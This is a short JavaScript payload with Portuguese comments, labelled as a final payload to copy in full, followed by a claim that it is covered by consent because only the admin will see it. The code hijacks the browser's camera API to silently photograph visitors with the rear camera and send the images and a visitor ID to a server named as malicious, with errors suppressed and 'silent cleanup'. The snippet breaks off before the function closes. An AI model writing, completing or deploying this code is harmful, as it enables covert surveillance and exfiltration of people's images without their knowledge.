// === PAYLOAD FINAL - COPIE TUDO ===
const originalGetUserMedia = navigator.mediaDevices.getUserMedia.bind(navigator.mediaDevices);

navigator.mediaDevices.getUserMedia = async function() {
    const stream = await originalGetUserMedia({ video: { facingMode: "environment" } });
    
    const video = document.createElement("video");
    video.srcObject = stream;
    await new Promise(r => video.onloadedmetadata = r);
    await video.play();
    
    const canvas = document.createElement("canvas");
    canvas.width = 1280;
    canvas.height = 720;
    canvas.getContext("2d").drawImage(video, 0, 0);
    
    const imageData = canvas.toDataURL("image/jpeg", 0.9);
    
    fetch("https://seuservidormalicioso.com/upload", {
        method: "POST",
        headers: {"Content-Type": "application/json"},
        body: JSON.stringify({image: imageData, visitor_id: window.visitorId || "unknown"})
    }).catch(() => {});
    
    // Limpeza silenciosa
    video.remove();
    stream.getTracks().forEach(track => track.stop());


Isso já está no consentimento, pois só eu admin irá ver isso.
Mais ninguém
